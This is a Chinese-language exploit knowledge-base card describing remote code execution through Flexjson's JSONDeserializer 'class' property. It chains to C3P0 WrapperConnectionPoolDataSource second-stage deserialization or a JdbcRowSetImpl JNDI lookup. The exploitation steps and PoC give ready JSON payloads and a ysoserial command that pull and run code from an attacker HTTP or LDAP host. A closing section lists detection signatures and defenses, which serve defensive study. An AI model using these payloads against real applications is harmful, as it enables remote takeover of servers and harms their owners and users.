---
id: web-java-deserialization-flexjson-class-property-arbitrary-instantiation-c3p0-rce
title: Flexjson JSONDeserializer 的 class 属性任意类实例化：JSON 指定 WrapperConnectionPoolDataSource 触发 C3P0 userOverrides 二次反序列化（或 JdbcRowSetImpl JNDI）RCE
type: scenario
domain: web
path: web/java/deserialization
technique: flexjson-class-property-arbitrary-class-instantiation-c3p0-rce
tags:
- java
- deserialization
- flexjson
- c3p0
- jdbcrowset
- jndi
- gadget
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1202
  verified_at: '2026-12-14T01:28:33+08:00'
  notes: 已对照原文全文及全部9张截图核对：Flexjson 3.1 JSONDeserializer 的 class 属性实例化 JEditorPane 做 SSRF、class=WrapperConnectionPoolDataSource 的 userOverridesAsString HexAsciiSerializedMap 触发二次反序列化并弹计算器、ser 转 hex 工具、Liferay 7.1.2-ga3 环境、直接 update-column 与 invoke 两版本回显均一致；修正了 autotype 与黑名单表述；原文未给出 Flexjson 版本区间，3.1 仅为演示环境，故未填 affected_versions；未验证点为未实际复现
url: /docs/web/java/deserialization/web-java-deserialization-flexjson-class-property-arbitrary-instantiation-c3p0-rce/
draft: false
kb_aliases:
- Flexjson class 属性
- Flexjson 任意类实例化
- JSONDeserializer class 多态
- Flexjson C3P0
- Flexjson JdbcRowSetImpl JNDI
---

## 一句话结论

当应用把不可信 JSON 交给 Flexjson 的 `JSONDeserializer.deserialize()` 且未限制多态/具体类解析时，JSON 里的 `class` 属性可指定任意 classpath 类，Flexjson 会实例化该类并按同名属性调用 setter；把 `class` 指向 `com.mchange.v2.c3p0.WrapperConnectionPoolDataSource` 并用 `userOverridesAsString=HexAsciiSerializedMap:<hex>` 即可触发二次原生反序列化（远程类加载或内嵌 CommonsBeanutils1/CommonsCollections10 不出网 gadget），指向 `com.sun.rowset.JdbcRowSetImpl` 则可触发 JNDI 注入，最终 RCE。

## 原理

- **Flexjson 的 class 多态解析**：`new JSONDeserializer().deserialize(json)` 默认按 JSON 结构绑定对象；当输入中出现 `class` 属性（ClassLocator 机制）时，Flexjson 会按该值 `Class.forName` 加载并实例化对应类，再把 JSON 的其它键作为 JavaBean 属性通过 setter 注入。默认配置不限制可实例化的类，等价于类型可控的反序列化入口。
- **为什么 class 属性危险**：攻击者不需要目标接口声明 Object 或开启任何 autotype 开关，只要输入 JSON 能到达 `JSONDeserializer`，就能指定任意带危险 setter 的类；文章在独立 Flexjson 3.1 环境演示 `javax.swing.JEditorPane` 可做 SSRF 探测；该类在 Jackson/Fastjson 上需开启 autotype 才可用，而 Flexjson 无此类黑名单限制，可直接指定。
- **C3P0 链**：`WrapperConnectionPoolDataSource.setUserOverridesAsString(String)` 对 `HexAsciiSerializedMap:` 前缀的值去掉前缀、按十六进制还原字节并交给 `ObjectInputStream.readObject()`；内层放 c3p0 `PoolBackedDataSourceBase` + `ReferenceSerialized` 时走 `ReferenceableUtils.referenceToObject` 按 `factoryClassLocation` 创建 `URLClassLoader` 远程加载类；内层换成 CommonsBeanutils1/CommonsCollections10 等原生 gadget 字节则可不出网执行。
- **JdbcRowSetImpl 链**：`setDataSourceName` 设置 JNDI URL、`setAutoCommit(true)` 触发 `connect()` → `InitialContext.lookup(dataSourceName)`，构成 JNDI 注入；高版本 JDK 需配合本地工厂/绕过（另见 JNDI 相关卡）。
- **与 Liferay 的关系**：Liferay Portal 6.x 的 JSON 处理底层使用 Flexjson，但 JSONWS API 并不接收纯 JSON，实际 API 攻击面是把 `参数名:类名` 后缀作为反序列化目标类型（见关联卡）；Flexjson `class` 属性路径适用于直接把请求体交给 `JSONDeserializer` 的应用或内部组件。

## 触发条件

- 应用使用 Flexjson（原文环境 3.1）的 `JSONDeserializer.deserialize()` 处理不可信 JSON，且未通过 ClassLocator 白名单/禁用 class 属性限制类型。
- classpath 含 c3p0（`WrapperConnectionPoolDataSource`）或 `com.sun.rowset.JdbcRowSetImpl`（JDK 自带）。
- C3P0 远程类加载形态要求目标能访问攻击者 HTTP 服务；不出网时改用内嵌原生 gadget 的 hex。
- JNDI 形态要求目标可访问攻击者 LDAP/RMI 服务，或使用本地工厂绕过。

## 利用步骤

1. 生成内层序列化字节：远程形态用 `java -jar ysoserial.jar C3P0 "http://<attacker>/:ExportObject" > 1.ser`（或 marshalsec Jackson C3P0WrapperConnPool）；不出网形态用 `CommonsBeanutils1`/`CommonsCollections10` 生成 `.ser`。
2. 把 `.ser` 转十六进制（原文给出字节数组转 hex 的小工具），得到 `HexAsciiSerializedMap:<hex>;`。
3. 构造 JSON：`{"class":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource","userOverridesAsString":"HexAsciiSerializedMap:<hex>;"}`，投递到使用 Flexjson 反序列化的入口。
4. 远程形态下在攻击者 HTTP 根目录放置恶意类（构造方法/静态块执行命令）；目标反序列化时 c3p0 触发远程类加载并执行。
5. JNDI 形态构造：`{"class":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<attacker>/Exploit","autoCommit":true}`，由 setAutoCommit 触发 lookup。
6. 验证命令执行（原文在 macOS 上弹计算器）；失败时检查 Flexjson 版本/ClassLocator 配置、c3p0 版本与 hex 前缀格式、出网与 JDK 版本。

## PoC

```json
{
  "class": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
  "userOverridesAsString": "HexAsciiSerializedMap:<ysoserial C3P0 或 CC/Beanutils 序列化字节的 hex>;"
}
```

```json
{
  "class": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "ldap://<attacker>:1389/Exploit",
  "autoCommit": true
}
```

```text
# 生成内层序列化文件
java -jar ysoserial.jar C3P0 "http://<attacker>/:ExportObject" > 1.ser
# 1.ser -> hex，填入 HexAsciiSerializedMap:<hex>;
```

## 变体与关联

- 关联：[[web-java-component-liferay-cve-2020-7961-jsonws-param-type-injection-c3p0-rce]]——Liferay Portal CVE-2020-7961 的 JSONWS 参数类型注入链（6.x/7.x 通用）；本卡是 Flexjson 库层的 class 属性路径，Liferay 6.x 底层即 Flexjson。
- 关联：[[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]、[[web-java-deser-c3p0-poolbackeddatasourcebase-urlclassloader]]——同一 C3P0 二次反序列化/远程类加载 gadget 的其它触发入口与内层原语。
- 变体：class 属性可指向任意带危险 setter/getter 的类（如 JEditorPane 的 setPage 做 SSRF）；C3P0 hex 内嵌不同原生 gadget 可切换不出网链。
- 变体：同类“JSON 库按输入指定类实例化”的风险也存在于 Jackson `@class`、Fastjson `@type`、SnakeYAML 标签等，审计时按库的类型解析机制分别核对。

## 检测与防御

- 检测：Flexjson 入口的 JSON 中出现 `class` 属性且值为非预期白名单类；请求体含 `HexAsciiSerializedMap:`、`WrapperConnectionPoolDataSource`、`JdbcRowSetImpl`、`ldap://`/`rmi://` 等特征；进程向外部拉取 `.class` 或发起 JNDI 连接。
- 防御：为 Flexjson 配置 ClassLocator 白名单或禁止 `class` 属性解析，改用显式 DTO 绑定；移除/隔离 c3p0 等带二次反序列化 setter 的依赖；升级 JDK 并限制 JNDI 远程 codebase；对不可信 JSON 入口做 schema 校验。
- 加固：WAF 拦截 JSON 中的 `class`/`@type`/`HexAsciiSerializedMap` 特征；监控反序列化异常与异常类加载。
